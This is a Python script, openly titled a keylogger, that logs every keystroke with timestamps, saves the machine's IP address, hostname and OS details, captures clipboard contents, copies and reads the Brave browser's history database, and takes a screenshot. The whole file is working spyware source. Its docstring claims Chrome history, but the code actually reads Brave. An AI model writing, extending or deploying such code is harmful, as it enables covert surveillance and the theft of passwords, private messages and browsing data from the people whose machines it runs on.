""" FINAL FIXED KEYLOGGER
Features:
1. Records keystrokes → logs.txt
2. Gets system info → system_info.xlsx
3. Gets clipboard contents → clipboard.txt
4. Extracts Chrome history → chrome_history.xlsx
5. Takes screenshot → screenshot.png
"""

from pynput.keyboard import Key, Listener
import socket, platform, datetime, sqlite3, os, shutil
import pandas as pd
from PIL import ImageGrab
import pyperclip   # instead of win32clipboard

# ================= KEYLOGGER =================
keys = []

special_keys = {
    "Key.space": " ",
    "Key.enter": "[ENTER]",
    "Key.tab": "[TAB]",
    "Key.backspace": "[BACKSPACE]",
    "Key.shift": "[SHIFT]",
    "Key.shift_r": "[SHIFT]",
    "Key.ctrl_l": "[CTRL]",
    "Key.ctrl_r": "[CTRL]",
    "Key.alt_l": "[ALT]",
    "Key.alt_r": "[ALT]",
    "Key.esc": "[ESC]"
}

def on_press(key):
    now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    k = str(key).replace("'", "")

    # Convert special keys to readable form
    if k in special_keys:
        k = special_keys[k]
    elif "Key." in k:  # Any other unknown special key
        k = f"[{k.upper()}]"

    # Write timestamp + key pressed
    with open("logs.txt", "a", encoding="utf-8") as f:
        f.write(f"{now}: Key pressed: {k}\n")

def on_release(key):
    if key == Key.esc:  # Stop logging when ESC is pressed
        return False


# ================= SYSTEM INFO =================
def system_info():
    date = datetime.date.today()
    ip_address = socket.gethostbyname(socket.gethostname())
    processor = platform.processor()
    system = platform.system()
    release = platform.release()
    host_name = socket.gethostname()

    data = {
        'Metric': ['Date','IP Address','Processor','System','Release','Host Name'],
        'Value': [date, ip_address, processor, system, release, host_name]
    }
    df = pd.DataFrame(data)
    df.to_excel("system_info.xlsx", index=False)

system_info()

# ================= CLIPBOARD =================
def copy_clipboard():
    try:
        current_date = datetime.datetime.now()
        clipboard_data = pyperclip.paste()
        with open("clipboard.txt", "a", encoding="utf-8") as f:
            f.write(f"\n[{current_date}] {clipboard_data}\n")
    except Exception:
        with open("clipboard.txt", "a") as f:
            f.write("Clipboard not available\n")

copy_clipboard()

# ================= CHROME HISTORY =================
def brave_history():
    try:
        # Get current Windows username dynamically
        user = os.getlogin()
        base_path = fr"C:\Users\{user}\AppData\Local\BraveSoftware\Brave-Browser\User Data"
        
        # Try Default first, else Profile 1, Profile 2...
        possible_paths = [
            os.path.join(base_path, "Default", "History"),
            os.path.join(base_path, "Profile 1", "History"),
            os.path.join(base_path, "Profile 2", "History"),
        ]

        history_path = None
        for path in possible_paths:
            if os.path.exists(path):
                history_path = path
                break

        if not history_path:
            raise FileNotFoundError("No Brave history file found")

        copy_path = "Brave_History_copy"
        shutil.copy2(history_path, copy_path)  # copy before reading

        conn = sqlite3.connect(copy_path)
        cursor = conn.cursor()

        cursor.execute("""SELECT url, title,
        datetime((last_visit_time/1000000)-11644473600,'unixepoch','localtime')
        AS last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 50""")

        history = cursor.fetchall()
        df = pd.DataFrame(history, columns=["URL","Title","Timestamp"])
        df.to_excel("brave_history.xlsx", index=False)

        conn.close()
        os.remove(copy_path)

    except Exception as e:
        with open("brave_history_error.txt", "w") as f:
            f.write(str(e))

brave_history()

# ================= SCREENSHOT =================
def screenshot():
    im = ImageGrab.grab()
    im.save("screenshot.png")

screenshot()

print("✅ Data collected: logs.txt, system_info.xlsx, clipboard.txt, chrome_history.xlsx, screenshot.png")
print("Press ESC to stop keylogger...")

# ================= RUN KEYLOGGER (BLOCKING) =================
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
